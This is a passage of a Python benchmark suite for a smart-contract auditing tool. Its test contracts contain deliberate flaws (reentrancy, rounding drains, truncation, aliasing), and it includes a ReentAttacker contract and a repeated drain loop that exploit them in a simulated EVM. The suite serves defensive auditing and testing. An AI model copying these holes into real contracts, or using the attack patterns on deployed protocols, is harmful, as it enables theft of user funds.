    traces = stitcher.compose_sequence([{"target": "GuardedVault", "sig": "exit(uint256)", "caller": ATTACKER, "args": [s_arg]}])

    # Ask: can exit() succeed when totalAssets < totalShares (insolvent state)?
    judo = UnsatCoreProofJudo.diagnose(
        traces[0],
        premises=lambda tr, c: [
            c.to_int(tr.storage_at(addr, sh_sl_key := K64(bv(ATTACKER), bv(sh_sl)), initial=True)) == 100,
            c.to_int(tr.storage_at(addr, ts_sl, initial=True)) == 100,
            c.to_int(tr.storage_at(addr, ta_sl, initial=True)) >= 50,
            c.to_int(tr.storage_at(addr, ta_sl, initial=True)) <= 1000,
            c.to_int(tr.storage_at(addr, K64(bv(ATTACKER), bv(ca_sl)), initial=True)) == 0,
        ],
        objective=lambda tr, c: c.to_int(tr.storage_at(addr, ta_sl, initial=True)) < c.to_int(tr.storage_at(addr, ts_sl, initial=True)),
    )
    assert judo.status == "UNSAT_CERTIFIED" and judo.vacuity_verified
    assert any("Vault/insolvent" in g["revert_hint"] for g in judo.blocking_guards), f"Expected Vault/insolvent in core: {judo.blocking_guards}"
    assert any("Vault/insolvent" in p["revert_hint"] for p in judo.counterfactual_pivots), f"Expected counterfactual pivot: {judo.counterfactual_pivots}"
    top_p = next(p for p in judo.counterfactual_pivots if "Vault/insolvent" in p["revert_hint"])
    print(f"[PASS B7] UnsatCoreProofJudo ({(time.perf_counter()-t0)*1000:.0f}ms): status={judo.status}, pinpointed={top_p['source_loc']} ({top_p['revert_hint']})")


# =============================================================================
# BENCHMARK 8: Real Archived 2026 Ethereum Block 25,583,087 Sky Bytecode Stress
# =============================================================================
def test_benchmark_8_real_mainnet_sky():
    t0 = time.perf_counter()
    m2 = load_offline_sky_m2_snapshot(M2_MAINNET_ROOT)
    evm = ConcreteEVM()
    addrs = evm.load_sky_m2(m2)
    vat_addr, jug_addr = addrs["MCD_VAT"], addrs["MCD_JUG"]

    vat_art = artifact_from_raw_bytecode(
        "MCD_VAT", m2["roles"]["MCD_VAT"]["code"], address=vat_addr,
        known_signatures=["init(bytes32)", "hope(address)", "move(address,address,uint256)", "grab(bytes32,address,address,address,int256,int256)"],
    )
    jug_art = artifact_from_raw_bytecode(
        "MCD_JUG", m2["roles"]["MCD_JUG"]["code"], address=jug_addr,
        known_signatures=["rely(address)", "file(bytes32,uint256)"],
    )
    assert len(vat_art.method_identifiers) >= 15, "Auto selector discovery should find >=15 Vat selectors!"

    stitcher = MultiContractStitcher(
        {vat_addr: vat_art, jug_addr: jug_art},
        initial_concrete_storage={vat_addr: m2["roles"]["MCD_VAT"]["storage"], jug_addr: m2["roles"]["MCD_JUG"]["storage"]},
    )
    report = stitcher.build_coupling_report(
        selectors_by_addr={
            vat_addr: ["init(bytes32)", "hope(address)", "move(address,address,uint256)"],
            jug_addr: ["rely(address)"],
        }
    )
    assert report.caller_classes["MCD_VAT.init(bytes32)"] == "PRIVILEGED_ADMIN"
    assert report.caller_classes["MCD_JUG.rely(address)"] == "PRIVILEGED_ADMIN"
    assert report.caller_classes["MCD_VAT.hope(address)"] == "PERMISSIONLESS_EOA"
    assert report.caller_classes["MCD_VAT.move(address,address,uint256)"] in ("PERMISSIONLESS_EOA", "OWNER_SCOPED_EOA")

    # Bit-exact symbolic<->concrete replay on REAL M2 MCD_VAT.move (both distinct AND self-transfer src == dst!)
    evm.sset(vat_addr, mapping_slot(ATTACKER, 5), 500 * RAY)
    st_move = MultiContractStitcher({vat_addr: vat_art})
    tr_self = st_move.compose_sequence([
        {"target": "MCD_VAT", "sig": "move(address,address,uint256)", "caller": ATTACKER, "args": [bv(ATTACKER), bv(ATTACKER), bv(100 * RAY)]}
    ])[0]
    s = z3.Solver()
    s.add(tr_self.full_cond, tr_self.storage_at(vat_addr, K64(bv(ATTACKER), bv(5)), initial=True) == bv(500 * RAY))
    assert s.check() == z3.sat
    m = s.model()
    txs = extract_concrete_txs_from_model(tr_self, m)
    tx_res, exact, _ = replay_and_differential_check(
        evm, txs, trace=tr_self, model=m, watch_slots=[(vat_addr, mapping_slot(ATTACKER, 5))]
    )
    assert exact and evm.sget(vat_addr, mapping_slot(ATTACKER, 5)) == 500 * RAY
    print(f"[PASS B8] Real Mainnet M2 Sky Bytecode ({(time.perf_counter()-t0)*1000:.0f}ms): discovered {len(vat_art.method_identifiers)} Vat selectors, auto-classified {report.caller_classes}, Vat.move(self) bit-exact={exact}")


# =============================================================================
# BENCHMARK 9: Cross-Contract Read-Only Reentrancy + Real Attacker Replay
# =============================================================================
def test_benchmark_9_readonly_reentrancy():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract DirtyVault {
        uint256 public totalAssets;
        uint256 public totalShares;
        mapping(address => uint256) public shares;
        function sharePrice() external view returns (uint256) {
            return (totalAssets * 1e18) / totalShares;
        }
        function withdraw(uint256 s) external {
            require(s > 0 && shares[msg.sender] >= s && totalShares > s, "wd");
            uint256 out = (s * totalAssets) / totalShares;
            // BUG: decrements totalShares BEFORE ETH call, but decrements totalAssets AFTER!
            // Mid-call sharePrice() = totalAssets / (totalShares - s) is artificially inflated!
            shares[msg.sender] -= s;
            totalShares -= s;
            (bool ok,) = payable(msg.sender).call{value: out}("");
            require(ok, "eth");
            totalAssets -= out;
        }
        receive() external payable {}
    }
    contract PriceConsumer {
        DirtyVault public immutable vault;
        mapping(address => uint256) public borrowed;
        constructor(address payable _v) { vault = DirtyVault(_v); }
        function borrowWithCollateral(uint256 collShares) external returns (uint256 credit) {
            require(collShares > 0, "zero");
            uint256 p = vault.sharePrice();
            credit = (collShares * p) / 1e18;
            borrowed[msg.sender] += credit;
        }
    }
    contract ReentAttacker {
        DirtyVault public immutable vault;
        PriceConsumer public immutable consumer;
        uint256 public reenterColl;
        constructor(address payable _v, address _c) {
            vault = DirtyVault(_v);
            consumer = PriceConsumer(_c);
        }
        function attack(uint256 wdShares, uint256 collShares) external {
            reenterColl = collShares;
            vault.withdraw(wdShares);
        }
        receive() external payable {
            if (reenterColl > 0) {
                uint256 c = reenterColl;
                reenterColl = 0;
                consumer.borrowWithCollateral(c);
            }
        }
    }
    """
    arts = compile_solidity({"Reent.sol": src})
    evm = ConcreteEVM()
    v_addr = evm.deploy_artifact(arts["DirtyVault"], DEPLOYER)
    c_addr = evm.deploy_artifact(arts["PriceConsumer"], DEPLOYER, [v_addr])
    att_contract = evm.deploy_artifact(arts["ReentAttacker"], ATTACKER, [v_addr, c_addr])

    # Clean 1:1 opening state: totalAssets=1000, totalShares=1000, att_contract holds 500 shares, vault holds 1000 ETH wei
    ta_sl = arts["DirtyVault"].slot_of("totalAssets").slot
    ts_sl = arts["DirtyVault"].slot_of("totalShares").slot
    sh_sl = arts["DirtyVault"].slot_of("shares").slot
    bor_sl = arts["PriceConsumer"].slot_of("borrowed").slot
    evm.sset(v_addr, ta_sl, 1000)
    evm.sset(v_addr, ts_sl, 1000)
    evm.sset(v_addr, mapping_slot(att_contract, sh_sl), 500)
    evm.balances[v_addr] = 1000

    # Step 1: Bytecode CEI & Read-Only Reentrancy scanner MUST detect DIRTY_MID_TX_READ_ONLY_AND_CEI!
    sym = SymbolicEVM()
    fs_wd = sym.lift_function(arts["DirtyVault"], "withdraw(uint256)", fixed_address=v_addr)
    alerts = ReentrancyProber.scan_cei_and_dirty_calls(arts["DirtyVault"], fs_wd)
    assert any(a["kind"] == "DIRTY_MID_TX_READ_ONLY_AND_CEI" for a in alerts), f"Expected dirty mid-tx alert, got {alerts}"

    # Step 2: Symbolic callback_hooks reentrancy synthesis (calling PriceConsumer.borrowWithCollateral(100) mid-withdraw!)
    stitcher = MultiContractStitcher(
        {v_addr: arts["DirtyVault"], c_addr: arts["PriceConsumer"]},
        initial_concrete_storage={v_addr: dict(evm.storage[v_addr]), c_addr: dict(evm.storage[c_addr])},
    )
    wd_sym = z3.BitVec("wd_reent", 256)
    bor_key = K64(bv(att_contract), bv(bor_sl))
    re_res = ReentrancyProber.synthesize_reentrancy(
        stitcher,
        entry_tx={"target": "DirtyVault", "sig": "withdraw(uint256)", "caller": att_contract, "args": [wd_sym]},
        callback_addr=att_contract,
        reentrant_call={"target": "PriceConsumer", "sig": "borrowWithCollateral(uint256)", "caller": att_contract, "args": [bv(100)]},
        objective=lambda tr, c: c.to_int(tr.storage_at(c_addr, bor_key, initial=False)) >= 200,  # Fair value is 100; require 2x inflation!
        premises=lambda tr, c: [c.to_int(wd_sym) >= 1, c.to_int(wd_sym) <= 500],
    )
    assert re_res["sat"], "Benchmark 9 failed to synthesize cross-contract read-only reentrancy!"
    wd_val = re_res["model"].eval(re_res["compiler"].to_int(wd_sym), model_completion=True).as_long()
    sym_borrowed = re_res["model"].eval(re_res["compiler"].to_int(re_res["trace"].storage_at(c_addr, bor_key, initial=False)), model_completion=True).as_long()

    # Step 3: Execute the REAL compiled ReentAttacker.attack(wd_val, 100) from unprivileged EOA ATTACKER on ConcreteEVM!
    tx_atk = ConcreteTx(ATTACKER, att_contract, abi_encode("attack(uint256,uint256)", [wd_val, 100]), label="ReentAttacker.attack")
    r_atk = evm.tx(tx_atk.caller, tx_atk.target, tx_atk.calldata)
    concrete_borrowed = evm.sget(c_addr, mapping_slot(att_contract, bor_sl))
    assert r_atk.ok and concrete_borrowed == sym_borrowed and concrete_borrowed >= 200, (
        f"Concrete mismatch: ok={r_atk.ok} concrete={concrete_borrowed} sym={sym_borrowed}"
    )
    v9 = evaluate_payability_gates(
        txs=[tx_atk], tx_results=[r_atk], symbolic_concrete_exact=(concrete_borrowed == sym_borrowed),
        privileged_addresses={DEPLOYER}, contract_addresses={v_addr, c_addr},
        attacker_net_delta=concrete_borrowed - 100, victim_net_delta=-(concrete_borrowed - 100),
        gas_cost_in_asset=1, min_material_gain=50, min_victim_loss=50,
    )
    assert v9.passed and v9.classification == "PAYABLE_CRITICAL"
    print(f"[PASS B9] Cross-Contract Read-Only Reentrancy ({(time.perf_counter()-t0)*1000:.0f}ms): alert=DIRTY_MID_TX_READ_ONLY_AND_CEI, wd={wd_val}, fair=100 -> borrowed={concrete_borrowed} (exact={concrete_borrowed==sym_borrowed}, verdict={v9.classification})")


# =============================================================================
# BENCHMARK 10: Concrete 50-Tx Drain + Bytecode Loop-Body N=100k Acceleration
# =============================================================================
def test_benchmark_10_multistep_loop_and_bytecode_recurrence():
    t0 = time.perf_counter()
    # 10A: Concrete 50-cycle (100-tx) execution of the B2 rounding drain on ConcreteEVM!
    src_r = """
    pragma solidity ^0.8.20;
    contract LoopRoundingVault {
        uint256 public totalAssets;
        uint256 public totalSupply;
        mapping(address => uint256) public shares;
        mapping(address => uint256) public cash;
        function deposit(uint256 amt) external {
            require(amt > 0 && cash[msg.sender] >= amt, "dep");
            uint256 s = (amt * totalSupply + totalAssets - 1) / totalAssets;
            require(s > 0, "zeroS");
            cash[msg.sender] -= amt;
            totalAssets += amt;
            totalSupply += s;
            shares[msg.sender] += s;
        }
        function withdraw(uint256 s) external {
            require(s > 0 && shares[msg.sender] >= s, "wd");
            uint256 amt = (s * totalAssets + totalSupply - 1) / totalSupply;
            require(amt <= totalAssets, "insolvent");
            shares[msg.sender] -= s;
            totalSupply -= s;
            totalAssets -= amt;
            cash[msg.sender] += amt;
        }
    }
    """
    arts_r = compile_solidity({"LoopRounding.sol": src_r})
    evm = ConcreteEVM()
    va = evm.deploy_artifact(arts_r["LoopRoundingVault"], DEPLOYER)
    ta_sl, ts_sl, sh_sl, ca_sl = (arts_r["LoopRoundingVault"].slot_of(k).slot for k in ("totalAssets", "totalSupply", "shares", "cash"))
    evm.sset(va, ta_sl, 10_000_000)
    evm.sset(va, ts_sl, 10_000_001)
    evm.sset(va, mapping_slot(ATTACKER, ca_sl), 1_000_000)
    for _ in range(50):
        assert evm.tx(ATTACKER, va, abi_encode("deposit(uint256)", [1])).ok
        s_bal = evm.sget(va, mapping_slot(ATTACKER, sh_sl))
        assert evm.tx(ATTACKER, va, abi_encode("withdraw(uint256)", [s_bal])).ok
    drain_50 = evm.sget(va, mapping_slot(ATTACKER, ca_sl)) - 1_000_000
    assert drain_50 == 50, f"Expected +50 profit over 50 concrete cycles, got {drain_50}"

    # 10B: Real Solidity bytecode loop -> SymbolicEVM JUMPDEST back-edge extraction -> N-step geometric acceleration!
    src_l = """
    pragma solidity ^0.8.20;
    contract CompoundingPool {
        uint256 public index;
        function compound(uint256 steps) external {
            for (uint256 i = 0; i < steps; i++) {
                index = index + (index * 1) / 100;
            }
        }
    }
    """
    arts_l = compile_solidity({"CompoundingPool.sol": src_l})
    cp = arts_l["CompoundingPool"]
    idx_sl = cp.slot_of("index").slot
    sym = SymbolicEVM(max_loop_unroll=3, record_reverts=False)
    fs_cp = sym.lift_function(cp, "compound(uint256)")
    assert any(ps.loop_bodies for ps in fs_cp.success_paths), "SymbolicEVM should capture 1-iteration loop_bodies!"

    acc = RoundingAmplificationReducer.extract_and_accelerate_loop(
        fs_cp,
        slot=idx_sl,
        initial_slot_value=10**18,
        target_delta=10**18,  # How many iterations to double index (+100%)?
        max_n=100_000,
    )
    assert acc["found_loop"] and acc["recurrence_kind"] == "geometric_compounding", f"Unexpected loop accel: {acc}"
    n_req = acc["amplification"].n_steps_required
    # Verify against exact integer compounding `(1.01)^n >= 2` -> n = 70!
    exact_x = 10**18
    exact_n = 0
    while exact_x < 2 * 10**18:
        exact_x = exact_x + exact_x // 100
        exact_n += 1
    assert n_req == exact_n, f"Accelerated n_req={n_req} != exact_n={exact_n}"
    print(f"[PASS B10] 50-Cycle Concrete Drain + Bytecode Loop Accel ({(time.perf_counter()-t0)*1000:.0f}ms): 100 concrete txs gain=+{drain_50}, loop_kind={acc['recurrence_kind']} ratio={acc['ratio']}, exact doubling n={n_req}")


# =============================================================================
# BENCHMARK 11: Autonomous Zero-Hint SeamAuditor + Continuum Bridge Export
# =============================================================================
def test_benchmark_11_autonomous_zero_hint_auditor():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract ZeroHintAliasToken {
        mapping(address => uint256) public balanceOf;
        function transfer(address to, uint256 amt) external returns (bool) {
            uint256 bf = balanceOf[msg.sender];
            uint256 bt = balanceOf[to];
            require(bf >= amt && amt > 0, "bal");
            balanceOf[msg.sender] = bf - amt;
            balanceOf[to] = bt + amt;
            return true;
        }
    }
    contract ZeroHintPackedVault {
        struct Acct { uint96 credit; uint160 owner; }
        mapping(address => Acct) public accts;
        mapping(address => uint256) public payout;
        function withdraw(uint256 amt) external {
            Acct memory a = accts[msg.sender];
            uint96 deb = uint96(amt);
            require(a.credit >= deb && amt > 0, "credit");
            unchecked { a.credit -= deb; }
            accts[msg.sender] = a;
            payout[msg.sender] += amt;
        }
    }
    contract ZeroHintRateEngine {
        uint256 public rate;
        uint256 public rho;
        uint256 public perSec;
        constructor() { rate = 1e18; rho = 1000; perSec = 1e15; }
        function drip() external returns (uint256) {
            if (block.timestamp > rho) {
                rate += (block.timestamp - rho) * perSec;
                rho = block.timestamp;
            }
            return rate;
        }
    }
    contract ZeroHintLendingPool {
        ZeroHintRateEngine public immutable engine;
        mapping(address => uint256) public debtArt;
        mapping(address => uint256) public cash;
        constructor(address _e) { engine = ZeroHintRateEngine(_e); }
        function repayAll() external returns (uint256 paid) {
            uint256 art = debtArt[msg.sender];
            require(art > 0, "no-debt");
            uint256 r = engine.rate();
            paid = (art * r) / 1e18;
            require(cash[msg.sender] >= paid, "no-cash");
            cash[msg.sender] -= paid;
            debtArt[msg.sender] = 0;
        }
    }
    contract ZeroHintAdminOnly {
        address public owner;
        uint256 public supply;
        constructor() { owner = msg.sender; }
        function adminMint(uint256 amt) external {
            require(msg.sender == owner, "onlyOwner");
            supply += amt;
        }
    }
    """
    arts = compile_solidity({"ZeroHintSuite.sol": src})
    evm = ConcreteEVM(timestamp=1000)
    a_tok = evm.deploy_artifact(arts["ZeroHintAliasToken"], DEPLOYER)
    a_pk = evm.deploy_artifact(arts["ZeroHintPackedVault"], DEPLOYER)
    a_eng = evm.deploy_artifact(arts["ZeroHintRateEngine"], DEPLOYER)
    a_pool = evm.deploy_artifact(arts["ZeroHintLendingPool"], DEPLOYER, [a_eng])
    a_adm = evm.deploy_artifact(arts["ZeroHintAdminOnly"], DEPLOYER)

    # Seed realistic clean non-empty state for ATTACKER
    evm.sset(a_pk, mapping_slot(ATTACKER, arts["ZeroHintPackedVault"].slot_of("accts").slot), 100 | (ATTACKER << 96))
    evm.sset(a_pool, mapping_slot(ATTACKER, arts["ZeroHintLendingPool"].slot_of("debtArt").slot), 1000)
    evm.sset(a_pool, mapping_slot(ATTACKER, arts["ZeroHintLendingPool"].slot_of("cash").slot), 10_000)

    deployed = {
        a_tok: arts["ZeroHintAliasToken"],
        a_pk: arts["ZeroHintPackedVault"],
        a_eng: arts["ZeroHintRateEngine"],
        a_pool: arts["ZeroHintLendingPool"],
        a_adm: arts["ZeroHintAdminOnly"],
    }
    # Run SeamAuditor with ZERO tx_specs, ZERO target slots, ZERO hints!
    bundle = SeamAuditor(deployed, evm=evm, probe_eoa=ATTACKER).audit(timeout_ms=3000)
    cats = {f.category: f for f in bundle.findings}
    assert "ZeroHintAdminOnly.adminMint(uint256)" in bundle.skipped_privileged, f"Admin fn not skipped: {bundle.skipped_privileged}"
    assert "ALIASING_INFLATION" in cats and cats["ALIASING_INFLATION"].concrete_verified, f"Missed aliasing: {bundle.findings}"
    assert "SILENT_BIT_TRUNCATION" in cats and cats["SILENT_BIT_TRUNCATION"].evidence["trunc_bits"] == 96, f"Missed uint96 truncation: {bundle.findings}"
    assert "STALE_ACCRUAL_ARBITRAGE" in cats and cats["STALE_ACCRUAL_ARBITRAGE"].concrete_verified, f"Missed stale accrual: {bundle.findings}"

    # Verify Continuum/War-Room bridge export writes valid JSON & Markdown cleanly
    with tempfile.TemporaryDirectory() as tmpd:
        out_paths = write_continuum_bundle(bundle, tmpd)
        assert all(p.is_file() and p.stat().st_size > 100 for p in out_paths.values())
    print(f"[PASS B11] Autonomous Zero-Hint SeamAuditor ({(time.perf_counter()-t0)*1000:.0f}ms): found {sorted(cats.keys())}, skipped_admin={bundle.skipped_privileged}, continuum_export=OK")


# =============================================================================
# BENCHMARK 12: Deep Archived Block 25,583,087 Sky 5-Contract + SUSDS Proxy
# =============================================================================
def test_benchmark_12_deep_mainnet_sky_5contract_proxy():
    t0 = time.perf_counter()
    m2 = load_offline_sky_m2_snapshot(M2_MAINNET_ROOT)
    evm = ConcreteEVM(timestamp=m2["timestamp"], block_number=m2["block_number"])
    addrs = evm.load_sky_m2(m2)

    susds_proxy = addrs["SUSDS"]
    susds_imp = addrs["SUSDS_IMP"]
    vat_addr = addrs["MCD_VAT"]
    jug_addr = addrs["MCD_JUG"]
    lse_addr = addrs["LOCKSTAKE_ENGINE"]
    sky_addr = addrs["SKY"]

    susds_art = artifact_from_raw_bytecode(
        "SUSDS_IMP", m2["roles"]["SUSDS_IMP"]["code"], address=susds_imp,
        known_signatures=["totalSupply()", "chi()", "rho()", "ssr()", "convertToAssets(uint256)", "rely(address)"],
    )
    vat_art = artifact_from_raw_bytecode("MCD_VAT", m2["roles"]["MCD_VAT"]["code"], address=vat_addr, known_signatures=["init(bytes32)", "hope(address)"])
    jug_art = artifact_from_raw_bytecode("MCD_JUG", m2["roles"]["MCD_JUG"]["code"], address=jug_addr, known_signatures=["rely(address)"])
    lse_art = artifact_from_raw_bytecode("LOCKSTAKE_ENGINE", m2["roles"]["LOCKSTAKE_ENGINE"]["code"], address=lse_addr, known_signatures=["rely(address)"])
    sky_art = artifact_from_raw_bytecode("SKY", m2["roles"]["SKY"]["code"], address=sky_addr, known_signatures=["totalSupply()", "rely(address)"])

    total_selectors = sum(len(a.method_identifiers) for a in (susds_art, vat_art, jug_art, lse_art, sky_art))
    assert total_selectors >= 70, f"Expected >= 70 discovered mainnet selectors, got {total_selectors}"

    # Test proxy -> impl resolution on REAL block 25,583,087 SUSDS proxy storage!
    stitcher = MultiContractStitcher(
        {susds_proxy: susds_art, susds_imp: susds_art, vat_addr: vat_art, jug_addr: jug_art, lse_addr: lse_art, sky_addr: sky_art},
        proxies={susds_proxy: susds_imp},
        initial_concrete_storage={
            susds_proxy: m2["roles"]["SUSDS"]["storage"],
            vat_addr: m2["roles"]["MCD_VAT"]["storage"],
            jug_addr: m2["roles"]["MCD_JUG"]["storage"],
            lse_addr: m2["roles"]["LOCKSTAKE_ENGINE"]["storage"],
            sky_addr: m2["roles"]["SKY"]["storage"],
        },
    )

    # Lift SUSDS_IMP.totalSupply() & chi() against SUSDS proxy's REAL block 25,583,087 storage and compare bit-exact
    # against ConcreteEVM executing SUSDS proxy's REAL DELEGATECALL -> SUSDS_IMP!
    for sig in ("totalSupply()", "chi()", "rho()"):
        tr = stitcher.compose_sequence(
            [{"target": susds_proxy, "sig": sig, "caller": ATTACKER, "args": []}],
            initial_timestamp=m2["timestamp"],
            initial_blocknum=m2["block_number"],
        )[0]
        s = z3.Solver()
        s.add(tr.full_cond)
        assert s.check() == z3.sat, f"SUSDS.{sig} lifting UNSAT"
        sym_ret = s.model().eval(tr.steps[0].return_words[0], model_completion=True).as_long()
        # Concrete execution goes through the REAL SUSDS EIP-1967 proxy DELEGATECALL bytecode!
        cr = evm.tx(ATTACKER, susds_proxy, abi_encode(sig, []))
        assert cr.ok, f"Concrete SUSDS proxy {sig} reverted: {cr.revert_reason}"
        conc_ret = int.from_bytes(cr.return_data[:32], "big")
        assert sym_ret == conc_ret and conc_ret > 0, f"SUSDS.{sig} mismatch: sym={sym_ret} vs conc={conc_ret}"

    # Verify automatic admin classification across SUSDS, LOCKSTAKE_ENGINE, and SKY real mainnet bytecodes
    rep = stitcher.build_coupling_report(
        selectors_by_addr={
            susds_imp: ["rely(address)"],
            lse_addr: ["rely(address)"],
            sky_addr: ["rely(address)"],
        }
    )
    assert rep.caller_classes["SUSDS_IMP.rely(address)"] == "PRIVILEGED_ADMIN"
    assert rep.caller_classes["LOCKSTAKE_ENGINE.rely(address)"] == "PRIVILEGED_ADMIN"
    assert rep.caller_classes["SKY.rely(address)"] == "PRIVILEGED_ADMIN"
    print(f"[PASS B12] Deep M2 Sky 5-Contract + SUSDS Proxy ({(time.perf_counter()-t0)*1000:.0f}ms): {total_selectors} live selectors discovered, SUSDS proxy DELEGATECALL totalSupply/chi/rho bit-exact=True, all 3 rely()=PRIVILEGED_ADMIN")


if __name__ == "__main__":
    t_all = time.perf_counter()
    test_benchmark_1_erc4626_inflation()
    test_benchmark_2_rounding_amplification()
    test_benchmark_3_feasibility_cliff()
    test_benchmark_4_stale_accrual()
    test_benchmark_5_aliasing_and_self_burn_gate()
    test_benchmark_6_uint96_truncation()
    test_benchmark_7_proof_judo()
    test_benchmark_8_real_mainnet_sky()
    test_benchmark_9_readonly_reentrancy()
    test_benchmark_10_multistep_loop_and_bytecode_recurrence()
    test_benchmark_11_autonomous_zero_hint_auditor()
    test_benchmark_12_deep_mainnet_sky_5contract_proxy()
    print(f"\nALL 12 REAL-BYTECODE BENCHMARKS PASSED IN {time.perf_counter() - t_all:.2f}s!")
